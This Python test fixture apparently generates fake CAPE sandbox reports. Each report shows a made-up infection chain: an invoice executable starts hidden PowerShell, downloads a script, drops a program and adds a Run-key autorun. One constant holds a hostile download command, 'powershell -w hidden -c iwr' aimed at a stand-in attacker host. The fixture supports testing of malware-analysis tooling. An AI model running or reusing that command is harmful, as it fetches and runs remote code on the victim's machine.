"""Builds small CAPE reports with made-up behaviour."""

import json
from typing import Any

SAMPLE = "c" * 64
CHILD = "powershell -w hidden -c iwr http://bad.example.com/a.ps1"


def call(number: int, seconds: str, api: str, *, status: bool = True, **given: Any) -> Any:
    return {
        "id": number,
        "timestamp": f"2026-12-26 10:00:{seconds}",
        "thread_id": "1",
        "category": "any",
        "api": api,
        "status": status,
        "return": "0x00000000",
        "arguments": [{"name": name, "value": value} for name, value in given.items()],
        "repeated": 0,
    }


def report(**changes: Any) -> dict[str, Any]:
    """An invoice that starts PowerShell, which downloads and starts another program."""
    run_key = r"HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Run\Updater"
    first = [
        call(0, "01,000", "NtReadFile", HandleName="C:\\a"),
        call(1, "02,500", "CreateProcessInternalW", CommandLine=CHILD, ProcessId="30"),
        call(2, "03,000", "NtCreateThreadEx", ProcessId="30"),
        call(3, "03,000", "NtCreateThreadEx", ProcessId="20"),
    ]
    second = [
        call(0, "04,000", "DnsQuery_W", status=False, Name="bad.example.com"),
        call(1, "05,000", "connect", ip="198.51.100.7", port="80"),
        call(2, "06,000", "NtWriteFile", HandleName="C:\\Users\\a\\b.exe"),
        call(3, "06,100", "NtWriteFile", HandleName="C:\\Users\\a\\b.exe"),
        call(4, "06,200", "NtWriteFile", HandleName="\\Device\\ConDrv"),
        call(5, "07,000", "RegSetValueExW", FullName=run_key, Buffer="C:\\Users\\a\\b.exe"),
        call(6, "08,000", "RegSetValueExW", status=False, FullName="HKLM\\x", Buffer="1"),
        call(7, "09,000", "CreateProcessInternalW", ApplicationName="C:\\b.exe", ProcessId="40"),
    ]

    def process(pid: int, parent: int, second: str, name: str, command: str, calls: Any) -> Any:
        return {
            "process_id": pid,
            "process_name": name,
            "parent_id": parent,
            "module_path": f"C:\\{name}",
            "first_seen": f"2026-12-26 10:00:{second}",
            "calls": calls,
            "environ": {"CommandLine": command},
        }

    made = {
        "statistics": {},
        "info": {
            "version": "2.4-CAPE",
            "started": "2026-12-26 09:59:00",
            "duration": 200,
            "machine": {"label": "win10"},
            "package": "exe",
            "route": "none",
        },
        "target": {"category": "file", "file": {"name": "invoice.exe", "sha256": SAMPLE}},
        "behavior": {
            "processes": [
                process(30, 20, "02,600", "powershell.exe", CHILD, second),
                process(20, 4, "00,500", "invoice.exe", '"C:\\invoice.exe"', first),
            ]
        },
        "network": {
            "dns": [
                {
                    "request": "bad.example.com",
                    "type": "A",
                    "answers": [{"type": "A", "data": "198.51.100.7"}],
                },
                {"request": "7.100.51.198.in-addr.arpa", "type": "PTR", "answers": []},
            ],
            "http": [{"uri": "http://bad.example.com/a.ps1", "method": "GET"}],
            "tcp": [
                {"src": "10.0.2.15", "dst": "8.8.4.4", "dport": 443, "time": 1.5},
                {"src": "10.0.2.15", "dst": "10.0.2.2", "dport": 445, "time": 1.5},
            ],
        },
        "dropped": [{"name": ["b.exe"], "guest_paths": ["C:\\b.exe"], "sha256": "d" * 64}],
        "CAPE": {"payloads": [], "configs": []},
        "signatures": [
            {
                "name": "persistence_autorun",
                "description": "Installs itself for autorun",
                "severity": 3,
                "data": [{"type": "call", "pid": 30, "cid": 5}, {"type": "call", "pid": 30}],
                "new_data": [],
            },
            {"name": "queries_locale", "description": "Reads the language", "severity": 1},
        ],
        "malscore": 7.5,
        "ttps": [
            {"ttp": "T1547.001", "signature": "persistence_autorun"},
            {"ttps": ["T1547", "bad"], "signature": "persistence_autorun"},
        ],
    }
    return {**made, **changes}


def written(made: Any) -> bytes:
    return json.dumps(made, indent=2).encode()
